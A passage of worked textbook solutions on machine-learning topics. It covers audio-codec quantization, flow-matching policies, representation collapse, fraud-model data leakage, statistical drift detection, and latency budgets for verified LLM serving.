**(a) `RVQ` bitrate, PCM compression, and Temporal-Depth sequence reduction:** With $N_c = 2048$ ($\log_2 2048 = 11\text{ bits/index}$), $N_q = 8$ codebooks at $f_s = 12.5\text{ Hz}$ require $R_{\mathrm{RVQ}} = 12.5 \times 8 \times 11 = 1{,}100\text{ bps} = \mathbf{1.10\text{ kbps}}$. Against raw $24\text{ kHz} \times 16\text{-bit} = 384.0\text{ kbps}$ PCM, compression is $384 / 1.10 = \mathbf{349.09\times}$. Over $60\text{ s}$, the Temporal Transformer steps $12.5 \times 60 = \mathbf{750}$ positions versus $17 \times 750 = \mathbf{12{,}750}$ flattened sequential tokens—a **$17\times$ sequence contraction** ($289\times$ fewer quadratic attention pairs).

**(b) Analytical `STE` and commitment gradients:** Since $\mathrm{sg}(\cdot)$ blocks reverse-mode Jacobians, $\partial\hat{\mathbf{z}}_{\mathrm{STE}} / \partial\mathbf{z} = \mathbf{I}$ and $\partial\hat{\mathbf{z}}_{\mathrm{STE}} / \partial\mathbf{e}_{k^*} = \mathbf{0}$, yielding:

$$
\nabla_{\mathbf{z}}\mathcal{L} = \nabla_{\hat{\mathbf{z}}_{\mathrm{STE}}}\mathcal{L}_{\mathrm{rec}}(\hat{\mathbf{z}}_{\mathrm{STE}}) + 2\beta_{\mathrm{vq}}\left(\mathbf{z} - \mathbf{e}_{k^*}\right), \qquad \nabla_{\mathbf{e}_{k^*}}\mathcal{L} = \beta_{\mathrm{vq}}\left(\mathbf{e}_{k^*} - \mathbf{z}\right)
$$

### Solution 21.3

**(a) MSE obstacle collision vs. Flow-Matching symmetry breaking:** Under symmetric bimodal demonstrations $P(\mathbf{A} = (\pm 1, 1)^\top \mid \mathbf{s}) = \frac{1}{2}$, minimizing $\mathbb{E}[\|\mathbf{a} - \mathbf{A}\|_2^2 \mid \mathbf{s}]$ produces conditional expectation $\pi^*(\mathbf{s}) = \frac{1}{2}(-1, 1)^\top + \frac{1}{2}(+1, 1)^\top = (0, 1)^\top = \mathbf{a}_{\mathrm{obs}}$, colliding directly into the obstacle. Under Conditional Flow Matching ($\mathbf{a}^{(\tau)} = (1 - \tau)\mathbf{a}^{(0)} + \tau\mathbf{A}$ with $\mathbf{a}^{(0)} \sim \mathcal{N}(\mathbf{0}, \mathbf{I})$), $\mathbf{a}^{(\tau)} \mid \mathbf{A} = (\pm 1, 1)^\top \sim \mathcal{N}((\pm\tau, \tau)^\top, (1 - \tau)^2\mathbf{I})$. By Bayes' rule at $\mathbf{a}^{(\tau)} = (a_1, a_2)^\top$, the posterior probability of the right-hand mode $\mathbf{a}_R = (+1, 1)^\top$ is:

$$
w_R(\mathbf{a}^{(\tau)}, \tau) = P(\mathbf{A} = \mathbf{a}_R \mid \mathbf{a}^{(\tau)}) = \sigma\!\left(\frac{2\tau\, a_1}{(1 - \tau)^2}\right), \qquad v_1^*(a_1, \tau) = \frac{(2 w_R - 1) - a_1}{1 - \tau}
$$

Because $\mathbb{P}(a_1^{(0)} = 0) = 0$, every initial Gaussian draw with $a_1^{(0)} > 0$ satisfies $w_R > \frac{1}{2}$ across $\tau \in (0, 1)$ and flows strictly to $(+1, 1)^\top$, while every draw with $a_1^{(0)} < 0$ flows symmetrically to $(-1, 1)^\top$.

**(b) `JEPA` effective singular-value rank:** Normalizing $p_i = \sigma_i / \sum_j \sigma_j$ (with $0\ln 0 \equiv 0$):
for $\boldsymbol{\sigma}^{(A)} = (10, 0, \dots, 0)$, $p_1 = 1 \implies \mathrm{erank}(\mathbf{Z}^{(A)}) = \exp(0) = \mathbf{1.00}$ (complete 1D collapse);
for $\boldsymbol{\sigma}^{(B)} = (2, 2, 2, 2, 2, 0, \dots, 0)$, $p_1 = \dots = p_5 = 0.20 \implies \mathrm{erank}(\mathbf{Z}^{(B)}) = \exp(-5 \times 0.20\ln 0.20) = e^{\ln 5} = \mathbf{5.00}$, exposing collapse across $11$ of $16$ latent axes despite non-zero norm.

---

## Chapter 22 Solutions — Production MLOps, LLMOps Observability, Drift Detection, and End-to-End System Design

### Solution 22.1

**(a) Cold-start fraud deletion under outer `ASOF` `WHERE` filtering:** True live fraud prevalence combines returning and cold-start cohorts:

$$
P(\mathrm{fraud}) = 0.85(0.004) + 0.15(0.060) = 0.0034 + 0.0090 = \mathbf{1.24\%}
$$

Cold-start devices ($15\%$ of checkout volume) generate $\frac{0.0090}{0.0124} = \frac{45}{62} \approx \mathbf{72.58\%}$ of all fraud events.
Applying an outer `WHERE f.feature_ts >= e.event_ts - INTERVAL '24 HOURS'` deletes $100\%$ of cold-start rows (`f.feature_ts IS NULL`), silently purging **$72.58\%$ of all fraudulent transactions** from training and distorting the surviving training base rate down by $3.1\times$ to **$0.40\%$**.

**(b) Tie-safe `PSI` on zero-inflated `failed_cvv_5m`:** Because $92\%$ of reference values equal `0`, deciles $10\% \dots 90\%$ all tie at `0`, causing naive $10$-bin slicing to create seven degenerate empty bins. Deduplicating tied quantiles above $\min(\mathrm{ref}) = 0$ (Listing 22.1) yields $M = 2$ valid bins (`{0}` vs. `{> 0}`) with $(p_1, p_2) = (0.92, 0.08)$ and $(q_1, q_2) = (0.72, 0.28)$:

$$
\mathrm{PSI} = (0.92 - 0.72)\ln\!\left(\frac{0.92}{0.72}\right) + (0.08 - 0.28)\ln\!\left(\frac{0.08}{0.28}\right) \approx 0.04902 + 0.25055 = \mathbf{0.2996}
$$

Since $\mathrm{PSI} = 0.300 > 0.25$, **severe drift** triggers immediate on-call paging and step-up 3DS / velocity containment.

### Solution 22.2

**(a) Gram-matrix permutation complexity in `MMD^2`:** Pooling $N = m + n = 1{,}000$ embeddings in $d = 1024$ creates $\binom{1000}{2} = 499{,}500$ unique pairs; at $\approx 3d = 3{,}072$ FLOPs per squared Euclidean distance, forming the RBF Gram matrix once costs $\approx 1.534 \times 10^9\text{ FLOPs}$.
Recomputing distances across $B_{\mathrm{perm}} = 1{,}000$ shuffles would cost $\mathbf{1.534 \times 10^{12}\text{ FLOPs}}$.
Reusing the cached zero-diagonal Gram matrix and total off-diagonal sum $S_{\mathrm{total}}$ requires only $500^2 + 500^2 = 5 \times 10^5$ scalar additions per shuffle via:

$$
S_{xy} = \frac{1}{2}\left(S_{\mathrm{total}} - S_{xx} - S_{yy}\right)
$$

Total work across all $1{,}000$ permutations drops to $1.534 \times 10^9 + 5.0 \times 10^8 = \mathbf{2.034 \times 10^9\text{ FLOPs}}$—a **$754\times$ speedup**.

**(b) Unadjusted `KS` alert fatigue vs. Benjamini-Hochberg `FDR`:** Testing $d = 200$ healthy stationary features independently at $\alpha = 0.05$ yields:

$$
\mathbb{E}[\text{False Alerts}] = d\alpha = 200(0.05) = \mathbf{10.0\text{/night}}, \qquad \mathbb{P}(\ge 1\text{ False Alert}) = 1 - (1 - 0.05)^{200} \approx \mathbf{99.9965\%}
$$

Benjamini-Hochberg step-up thresholding ($p_{(k)} \le \frac{k}{200}q$ at $q = 0.05$) bounds the global-null false-alarm probability to **$\le 5.0\%$** while retaining substantially higher detection power than Bonferroni ($\alpha / 200 = 0.00025$) when multiple correlated features genuinely shift.

### Solution 22.3

**(a) Synchronous post-generation NLI vs. two-tier streaming verification:** Pre-generation stages plus prefill and streaming gateway/network overhead consume $15 + 65 + 45 + 700 + 75 = \mathbf{900\text{ ms}}$, while $160$ output tokens at $18\text{ ms/tok}$ require $2{,}880\text{ ms}$ ($360\text{ ms}$ per $20$-token sentence):

- **Synchronous full-answer NLI gate:** Buffers all $2{,}880\text{ ms}$ of decode plus $8 \times 25\text{ ms} = 200\text{ ms}$ of sequential NLI checks before emitting Token 1, inflating **`p95 TTFT` to $900 + 2{,}880 + 200 = \mathbf{3{,}980\text{ ms}}$** ($4.42\times$ above the $900\text{ ms}$ SLO).
- **Two-tier streaming pipeline:** Emits Token 1 immediately upon prefill completion at **`p95 TTFT` $= \mathbf{900\text{ ms}}$** (meeting SLO) and overlaps each $25\text{ ms}$ sentence NLI check concurrently with the next $360\text{ ms}$ sentence decode, finishing verified delivery at $900 + 2{,}880 + 25 = \mathbf{3{,}805\text{ ms}}$.

**(b) Fast pre-generation abstention latency and GPU savings:** Unanswerable queries ($\max_d s_{\mathrm{CE}}(q, d) < \tau_{\mathrm{abstain}}$, $18\%$ of traffic) exit immediately after Cross-Encoder scoring in $15 + 65 + 45 + 20\text{ ms}$ (short non-streamed abstention round-trip) $= \mathbf{145\text{ ms}}$ (`< 150 ms`), bypassing all $700 + 2{,}880 = 3{,}580\text{ ms}$ of LLM GPU occupancy per abstained request and saving **$18.0\%$ of total LLM GPU prefill-and-decode compute**.
